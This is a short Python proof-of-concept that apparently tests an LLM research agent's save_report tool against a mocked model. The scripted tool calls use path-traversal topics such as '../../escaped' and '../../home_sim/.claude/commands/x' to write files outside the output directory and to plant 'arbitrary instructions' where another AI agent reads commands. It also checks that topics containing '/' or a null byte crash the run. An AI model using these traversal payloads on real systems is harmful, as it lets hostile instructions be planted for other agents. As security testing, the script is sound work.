from common import *
import glob
from agents.research_graph import run_research
def research(topic_arg, content="PWNED-CANARY"):
    post("/_reset"); post("/_script", [{"content":"plan"},{"content":"done"},
        {"tool_calls":[{"name":"save_report","args":{"content":content,"topic":topic_arg}}]},{"content":"# Final report"}])
    return run_research("harmless topic")
# 1. traversal: LLM picks the 'topic' argument
research("../../escaped")
print("P1 written outside ./output and outside the app dir:", [os.path.relpath(p, BASE) for p in glob.glob(BASE+"/escaped_*.md")])
os.makedirs(BASE+"/home_sim/.claude/commands", exist_ok=True)
research("../../home_sim/.claude/commands/x", "arbitrary instructions")
print("P2 planted in another dir:", [os.path.relpath(p, BASE) for p in glob.glob(BASE+"/home_sim/.claude/commands/*")])
# 2. benign topic containing '/' crashes the whole run
for t in ("CI/CD pipelines", "TCP/IP basics", "bad\x00name"):
    try:
        research(t); print("P3", repr(t), "-> ok")
    except Exception as e:
        print("P3", repr(t), "-> whole run raised", type(e).__name__)
